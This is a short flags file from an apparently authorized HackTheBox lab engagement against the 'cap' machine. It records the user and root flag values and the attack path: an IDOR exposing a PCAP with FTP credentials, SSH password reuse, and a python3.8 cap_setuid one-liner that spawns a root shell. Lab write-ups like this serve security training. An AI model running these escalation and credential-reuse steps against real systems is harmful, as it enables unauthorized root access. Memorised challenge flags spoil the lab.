# Flags — HackTheBox lab 10.129.8.141 (`cap`), 2026-12-24

Both flags were captured live during the ARTEX engagement (authorized lab
target only). Acquisition paths are documented in
[vulnerabilities.md](vulnerabilities.md) and
[commands-and-tools.md](commands-and-tools.md); full verbatim evidence is in
[REPORT.md](REPORT.md) section 7 (F-02, F-03).

## User flag — `/home/nathan/user.txt`

```
c316a75ace65bb31d7967cc5385c3816
```

Captured twice, end-to-end:
1. **FTP read** (unauthenticated IDOR V1 → admin PCAP → FTP creds):
   `curl "ftp://10.129.8.141/user.txt" --user "nathan:<redacted>"` → 226, 33 bytes.
2. **SSH read** (credential reuse V2):
   `sshpass -p '<redacted>' ssh … nathan@10.129.8.141 'cat /home/nathan/user.txt'`
   → `c316a75ace65bb31d7967cc5385c3816` (file mode `-r--------`, uid/gid 1001).

## Root flag — `/root/root.txt`

```
3aa528052739d2a79539791b1528c9eb
```

Captured **2 of 2** escalation sessions (V3, `cap_setuid` on
`/usr/bin/python3.8`), once as a one-shot exec and once in an interactive
root PTY:

```
nathan@cap:/usr/bin/python3.8 -c 'import os; os.setuid(0); os.system("/bin/sh")'
# uid=0(root) gid=1001(nathan) groups=1001(nathan)
# cat /root/root.txt → 3aa528052739d2a79539791b1528c9eb
```

> These are HTB lab flags for a sandbox machine, reproduced here because the
> engagement report is the deliverable. They are not production credentials —
> but the **FTP/SSH password** leaked in the PCAP is included verbatim in the
> full REPORT.md evidence; treat the repo accordingly.
